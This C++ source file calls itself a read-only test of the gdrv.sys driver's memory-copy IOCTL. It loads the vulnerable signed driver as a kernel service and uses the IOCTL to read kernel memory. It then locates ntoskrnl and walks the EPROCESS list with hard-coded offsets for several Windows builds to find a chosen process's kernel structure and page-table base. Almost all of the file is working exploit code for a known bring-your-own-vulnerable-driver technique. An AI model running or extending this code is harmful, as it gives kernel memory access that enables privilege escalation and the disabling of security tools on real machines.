/* test_gio.cpp — Safe read-only test for gdrv.sys IOCTL_GIO_MEMCPY.
 * Tests: load gdrv, open GIO, read ntoskrnl MZ, find PsActiveProcessHead,
 * walk EPROCESS list, find System (PID 4), verify offsets, then find a
 * target PID if given on command line.
 * NO KERNEL WRITES. Only reads.
 */
#include <windows.h>
#include <winternl.h>
#include <winioctl.h>
#include <psapi.h>
#include <stdio.h>
#include <string.h>

#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "ntdll.lib")

#define FILE_DEVICE_GIO  0xC350
#define IOCTL_GIO_MEMCPY CTL_CODE(FILE_DEVICE_GIO, 0xA02, METHOD_BUFFERED, FILE_ANY_ACCESS)

typedef struct { ULONG64 Dst; ULONG64 Src; DWORD Size; } GIO_IN;

typedef NTSTATUS(WINAPI* fNtDIOC)(HANDLE, HANDLE, PVOID, PVOID,
    PIO_STATUS_BLOCK, ULONG, PVOID, ULONG, PVOID, ULONG);
static fNtDIOC g_pdioc;
static HANDLE g_gio = INVALID_HANDLE_VALUE;

static int kcopy(void* dst, ULONG64 src, DWORD sz) {
    GIO_IN in = { (ULONG64)dst, src, sz };
    IO_STATUS_BLOCK iosb = {};
    NTSTATUS st = g_pdioc(g_gio, NULL, NULL, NULL, &iosb,
                          IOCTL_GIO_MEMCPY, &in, sizeof(in), NULL, 0);
    return st >= 0;
}
static ULONG64 kr64(ULONG64 a) { ULONG64 v=0; kcopy(&v,a,8); return v; }
static ULONG   kr32(ULONG64 a) { ULONG   v=0; kcopy(&v,a,4); return v; }

int main(int argc, char** argv) {
    ULONG target_pid = 0;
    if (argc >= 2) target_pid = atoi(argv[1]);

    printf("=== gdrv.sys IOCTL test (READ-ONLY) ===\n\n");

    g_pdioc = (fNtDIOC)GetProcAddress(GetModuleHandleA("ntdll"), "NtDeviceIoControlFile");

    /* 1. Load gdrv */
    SC_HANDLE scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_ALL_ACCESS);
    if (!scm) { printf("[-] OpenSCManager: %lu\n", GetLastError()); return 1; }
    char mydir[MAX_PATH];
    GetModuleFileNameA(NULL, mydir, MAX_PATH);
    char* sl = strrchr(mydir, '\\'); if (sl) *(sl+1)=0;
    char gpath[MAX_PATH]; sprintf_s(gpath, "%sgdrv.sys", mydir);
    wchar_t wpath[MAX_PATH];
    MultiByteToWideChar(CP_ACP, 0, gpath, -1, wpath, MAX_PATH);

    SC_HANDLE svc = CreateServiceW(scm, L"GIO", L"GIO",
        SERVICE_ALL_ACCESS, SERVICE_KERNEL_DRIVER, SERVICE_DEMAND_START,
        SERVICE_ERROR_IGNORE, wpath, NULL, NULL, NULL, NULL, NULL);
    if (!svc && GetLastError() == ERROR_SERVICE_EXISTS)
        svc = OpenServiceW(scm, L"GIO", SERVICE_ALL_ACCESS);
    if (!svc) { printf("[-] CreateService: %lu\n", GetLastError()); return 1; }
    if (!StartServiceW(svc, 0, NULL)) {
        DWORD e = GetLastError();
        if (e != ERROR_SERVICE_ALREADY_RUNNING && e != 183)
            printf("[!] StartService: %lu (continuing anyway)\n", e);
    }
    printf("[+] gdrv.sys loaded\n");

    /* 2. Open GIO */
    g_gio = CreateFileW(L"\\\\.\\GIO", GENERIC_READ | GENERIC_WRITE,
                         FILE_SHARE_READ | FILE_SHARE_WRITE, NULL,
                         OPEN_EXISTING, 0, NULL);
    if (g_gio == INVALID_HANDLE_VALUE) {
        printf("[-] Cannot open \\\\.\\GIO: %lu\n", GetLastError());
        goto done;
    }
    printf("[+] GIO device opened\n");

    /* 3. Find ntoskrnl */
    ULONG64 kbase = 0;
    { LPVOID d[1024]; DWORD n; EnumDeviceDrivers(d, sizeof(d), &n);
      for (DWORD i=0; i<n/sizeof(LPVOID); i++) {
          char nm[256]; GetDeviceDriverBaseNameA(d[i], nm, 256);
          if (!_stricmp(nm, "ntoskrnl.exe")) { kbase=(ULONG64)d[i]; break; }
      }
    }
    if (!kbase) { printf("[-] ntoskrnl not found\n"); goto done; }
    printf("[+] ntoskrnl @ 0x%llX\n", (unsigned long long)kbase);

    /* 4. Test IOCTL: read MZ header */
    USHORT mz = 0;
    if (!kcopy(&mz, kbase, 2)) { printf("[-] IOCTL read FAILED\n"); goto done; }
    printf("[+] ntoskrnl[0:2] = 0x%04X (%s)\n", mz, mz == 0x5A4D ? "MZ OK" : "BAD!");
    if (mz != 0x5A4D) goto done;

    /* 5. Find PsActiveProcessHead */
    HMODULE uNt = LoadLibraryExA("ntoskrnl.exe", NULL, DONT_RESOLVE_DLL_REFERENCES);
    ULONG64 head = 0;
    if (uNt) {
        FARPROC p = GetProcAddress(uNt, "PsActiveProcessHead");
        if (p) {
            head = kbase + ((ULONG64)p - (ULONG64)uNt);
            printf("[+] PsActiveProcessHead @ 0x%llX\n", (unsigned long long)head);
        } else {
            /* Try PsInitialSystemProcess */
            FARPROC pSys = GetProcAddress(uNt, "PsInitialSystemProcess");
            if (pSys) {
                ULONG64 off = (ULONG64)pSys - (ULONG64)uNt;
                ULONG64 sysEproc = kr64(kbase + off);
                printf("[+] PsInitialSystemProcess -> EPROCESS @ 0x%llX\n", (unsigned long long)sysEproc);
                if (sysEproc) head = sysEproc; /* will walk from System's links */
            }
        }
        FreeLibrary(uNt);
    }
    if (!head) { printf("[-] Cannot find process list\n"); goto done; }

    /* 6. Walk EPROCESS list and try offset tables */
    printf("\n=== Probing EPROCESS offsets ===\n");
    struct { int links, pid, dtb, name; const char* label; } otbl[] = {
        { 0x448, 0x440, 0x028, 0x5A8, "26100" },
        { 0x448, 0x440, 0x028, 0x5B0, "26200+" },
        { 0x448, 0x440, 0x028, 0x5A0, "24H2-alt" },
        { 0x448, 0x440, 0x028, 0x598, "23H2" },
        { 0x2F0, 0x2E8, 0x028, 0x450, "W10-old" },
    };

    int best = -1;
    for (int t = 0; t < 5; t++) {
        /* If head is PsActiveProcessHead (a LIST_HEAD), walk it */
        ULONG64 flink = kr64(head);
        if (!flink) continue;
        int found_sys = 0;
        for (int i = 0; i < 512 && flink && flink != head; i++) {
            ULONG64 ep = flink - otbl[t].links;
            ULONG pid = kr32(ep + otbl[t].pid);
            if (pid == 4) {
                char nm[16]={}; kcopy(nm, ep + otbl[t].name, 15); nm[15]=0;
                ULONG64 dtb = kr64(ep + otbl[t].dtb);
                printf("  [%s] PID 4 name='%s' DTB=0x%llX", otbl[t].label, nm,
                       (unsigned long long)dtb);
                if (_strnicmp(nm, "System", 6) == 0 && dtb > 0) {
                    printf(" ** MATCH **\n");
                    if (best < 0) best = t;
                    found_sys = 1;
                } else {
                    printf(" (no match)\n");
                }
                break;
            }
            flink = kr64(flink);
        }
        if (!found_sys) printf("  [%s] PID 4 not found\n", otbl[t].label);
    }

    if (best < 0) { printf("[-] No working offset set found\n"); goto done; }
    printf("\n[+] Using offsets: %s (links=0x%X pid=0x%X dtb=0x%X name=0x%X)\n",
        otbl[best].label, otbl[best].links, otbl[best].pid, otbl[best].dtb, otbl[best].name);

    /* 7. If target PID given, find it */
    if (target_pid) {
        printf("\n=== Looking for PID %lu ===\n", target_pid);
        ULONG64 flink = kr64(head);
        for (int i = 0; i < 512 && flink && flink != head; i++) {
            ULONG64 ep = flink - otbl[best].links;
            ULONG pid = kr32(ep + otbl[best].pid);
            if (pid == target_pid) {
                char nm[16]={}; kcopy(nm, ep + otbl[best].name, 15); nm[15]=0;
                ULONG64 dtb = kr64(ep + otbl[best].dtb);
                printf("[+] Found: EPROCESS=0x%llX name='%s' DTB=0x%llX\n",
                    (unsigned long long)ep, nm, (unsigned long long)dtb);
                break;
            }
            flink = kr64(flink);
        }
    } else {
        /* List first 20 processes */
        printf("\n=== Process list (first 20) ===\n");
        ULONG64 flink = kr64(head);
        for (int i = 0; i < 20 && flink && flink != head; i++) {
            ULONG64 ep = flink - otbl[best].links;
            ULONG pid = kr32(ep + otbl[best].pid);
            char nm[16]={}; kcopy(nm, ep + otbl[best].name, 15); nm[15]=0;
            printf("  PID %5lu  %s\n", pid, nm);
            flink = kr64(flink);
        }
    }

done:
    if (g_gio != INVALID_HANDLE_VALUE) CloseHandle(g_gio);
    /* Unload */
    if (svc) {
        SERVICE_STATUS ss; ControlService(svc, SERVICE_CONTROL_STOP, &ss);
        DeleteService(svc); CloseServiceHandle(svc);
    }
    CloseServiceHandle(scm);
    return 0;
}
